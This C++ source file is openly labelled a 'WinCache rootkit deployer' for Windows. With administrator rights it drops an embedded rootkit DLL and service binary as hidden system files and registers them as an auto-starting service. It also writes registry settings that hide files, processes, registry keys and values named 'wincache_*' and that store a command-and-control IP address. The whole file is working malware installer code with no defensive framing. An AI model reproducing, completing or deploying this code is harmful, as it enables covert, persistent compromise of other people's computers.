#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <wchar.h>
#include <shellapi.h>
#pragma comment(lib, "shell32.lib")
#include "config.h"
#include "Raw.h"

#pragma warning(disable:4996)

static BOOL IsElevated() {
    BOOL elevated = FALSE;
    HANDLE token = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        TOKEN_ELEVATION e = { 0 };
        DWORD sz = sizeof(e);
        if (GetTokenInformation(token, TokenElevation, &e, sizeof(e), &sz)) elevated = e.TokenIsElevated;
        CloseHandle(token);
    }
    return elevated;
}

static BOOL Exists(const wchar_t* path) {
    return GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES;
}

static BOOL WriteBytes(const wchar_t* path, const unsigned char* data, size_t len) {
    FILE* f = _wfopen(path, L"wb");
    if (!f) return FALSE;
    size_t written = fwrite(data, 1, len, f);
    fclose(f);
    return written == len;
}

/* runtime policy block (replaces driver IOCTL config) */
static BOOL WriteDword(HKEY key, const wchar_t* name, DWORD v) {
    return RegSetValueExW(key, name, 0, REG_DWORD, (const BYTE*)&v, sizeof(v)) == ERROR_SUCCESS;
}

static BOOL WriteMulti(HKEY key, const wchar_t* name, const wchar_t* const* items, DWORD count) {
    size_t chars = 2;
    for (DWORD i = 0; i < count; i++) chars += wcslen(items[i]) + 1;
    wchar_t* buf = (wchar_t*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, chars * sizeof(wchar_t));
    if (!buf) return FALSE;
    wchar_t* p = buf;
    for (DWORD i = 0; i < count; i++) {
        size_t l = wcslen(items[i]) + 1;
        memcpy(p, items[i], l * sizeof(wchar_t));
        p += l;
    }
    BOOL ok = RegSetValueExW(key, name, 0, REG_MULTI_SZ, (const BYTE*)buf,
        (DWORD)(chars * sizeof(wchar_t))) == ERROR_SUCCESS;
    HeapFree(GetProcessHeap(), 0, buf);
    return ok;
}

static void WritePolicy(DWORD state, DWORD deny, const wchar_t* c2ip, const wchar_t* extraPath) {
    HKEY key = nullptr;
    LONG rc = RegCreateKeyExW(HKEY_LOCAL_MACHINE, RK_CONFIG_KEY, 0, nullptr, 0, KEY_SET_VALUE, nullptr,
        &key, nullptr);
    if (rc != ERROR_SUCCESS) {
        printf("[-] config key create failed: rc=%ld\n", rc);
        return;
    }
    WriteDword(key, RK_CONFIG_VALUE_STATE, state);
    WriteDword(key, RK_CONFIG_VALUE_DENY, deny);
    const wchar_t* paths[2] = { HIDE_PATH, extraPath };
    DWORD np = (extraPath && *extraPath) ? 2 : 1;
    WriteMulti(key, RK_CONFIG_VALUE_HIDEPATHS, paths, np);
    const wchar_t* imgs[1] = { L"wincache_*" };
    WriteMulti(key, RK_CONFIG_VALUE_HIDEIMAGES, imgs, 1);
    const wchar_t* rkeys[1] = { L"wincache_*" };
    WriteMulti(key, RK_CONFIG_VALUE_HIDEREGKEYS, rkeys, 1);
    const wchar_t* rvals[1] = { L"wincache_*" };
    WriteMulti(key, RK_CONFIG_VALUE_HIDEREGVALUES, rvals, 1);
    const wchar_t* trusted[3] = { L"Uninstall.exe", L"UnloadTool.exe", L"Deployer.exe" };
    WriteMulti(key, RK_CONFIG_VALUE_TRUSTED, trusted, 3);
    if (c2ip && *c2ip) {
        const wchar_t* ips[1] = { c2ip };
        WriteMulti(key, RK_CONFIG_VALUE_C2IPS, ips, 1);
    } else {
        WriteMulti(key, RK_CONFIG_VALUE_C2IPS, nullptr, 0);
    }
    RegCloseKey(key);
    printf("[+] Policy: State=%lu DenyAccess=%lu C2=%ls ExtraPath=%ls\n", state, deny,
        (c2ip && *c2ip) ? c2ip : L"-", (extraPath && *extraPath) ? extraPath : L"-");
}

int main() {
    printf("[*] WinCache rootkit deployer v%s\n", RK_VERSION);
    if (!IsElevated()) {
        puts("[-] Administrator privilege required.");
        return 1;
    }

    int ac = 0;
    wchar_t** av = CommandLineToArgvW(GetCommandLineW(), &ac);
    DWORD state = 1, deny = 1;
    const wchar_t* c2ip = nullptr;
    const wchar_t* extraPath = nullptr;
    static wchar_t c2buf[64] = { 0 };
    static wchar_t extraBuf[300] = { 0 };
    bool configOnly = false;
    for (int i = 1; av && i < ac; i++) {
        const wchar_t* a = av[i];
        if (wcscmp(a, L"--state") == 0 && i + 1 < ac) state = _wtoi(av[++i]);
        else if (wcscmp(a, L"--deny") == 0 && i + 1 < ac) deny = _wtoi(av[++i]);
        else if (wcscmp(a, L"--c2ip") == 0 && i + 1 < ac) { wcsncpy_s(c2buf, av[++i], _TRUNCATE); c2ip = c2buf; }
        else if (wcscmp(a, L"--extra-path") == 0 && i + 1 < ac) { wcsncpy_s(extraBuf, av[++i], _TRUNCATE); extraPath = extraBuf; }
        else if (wcscmp(a, L"--config-only") == 0) configOnly = true;
    }
    if (av) LocalFree(av);
    printf("[*] Policy args: state=%lu deny=%lu c2=%ls extra=%ls\n", state, deny,
        c2ip ? c2ip : L"-", extraPath ? extraPath : L"-");
    if (configOnly) {
        WritePolicy(state, deny, c2ip, extraPath);
        puts("[+] Config-only update done.");
        return 0;
    }

    if (!Exists(HIDE_PATH)) {
        if (!CreateDirectoryW(HIDE_PATH, nullptr)) {
            DWORD err = GetLastError();
            if (err != ERROR_ALREADY_EXISTS) {
                printf("[-] CreateDirectoryW failed: %lu\n", err);
                return 1;
            }
        }
    }

    if (!WriteBytes(RK_DLL_PATH, rkDll, sizeof(rkDll))) {
        printf("[-] write DLL failed: %lu\n", GetLastError());
        return 1;
    }
    if (!WriteBytes(RK_SERVICE_PATH, rkService, sizeof(rkService))) {
        printf("[-] write service failed: %lu\n", GetLastError());
        return 1;
    }
    SetFileAttributesW(RK_DLL_PATH, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    SetFileAttributesW(RK_SERVICE_PATH, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    puts("[+] Files extracted.");

    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) {
        printf("[-] OpenSCManager failed: %lu\n", GetLastError());
        return 1;
    }

    SC_HANDLE svc = OpenServiceW(scm, RK_SERVICE_NAME, SERVICE_ALL_ACCESS);
    if (!svc) {
        svc = CreateServiceW(scm, RK_SERVICE_NAME, RK_SERVICE_DISPLAY,
            SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS, SERVICE_AUTO_START,
            SERVICE_ERROR_NORMAL, RK_SERVICE_PATH, nullptr, nullptr, nullptr,
            nullptr, nullptr);
        if (!svc) {
            printf("[-] CreateService failed: %lu\n", GetLastError());
            CloseServiceHandle(scm);
            return 1;
        }
        SERVICE_DESCRIPTIONW desc = { (LPWSTR)RK_SERVICE_DESCRIPTION };
        ChangeServiceConfig2W(svc, SERVICE_CONFIG_DESCRIPTION, &desc);
        puts("[+] Service created.");
    } else {
        puts("[*] Service already exists.");
    }

    WritePolicy(state, deny, c2ip, extraPath);

    if (!StartServiceW(svc, 0, nullptr)) {
        DWORD err = GetLastError();
        if (err != ERROR_SERVICE_ALREADY_RUNNING) {
            printf("[!] StartService returned: %lu\n", err);
        }
    }
    SERVICE_STATUS_PROCESS ssp = { 0 };
    DWORD needed = 0;
    for (int i = 0; i < 20; i++) {
        if (QueryServiceStatusEx(svc, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &needed)) {
            if (ssp.dwCurrentState == SERVICE_RUNNING) break;
        }
        Sleep(250);
    }
    printf("[*] Service state: %lu (4=RUNNING)\n", ssp.dwCurrentState);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    puts("[+] Deploy finished.");
    return (ssp.dwCurrentState == SERVICE_RUNNING) ? 0 : 2;
}
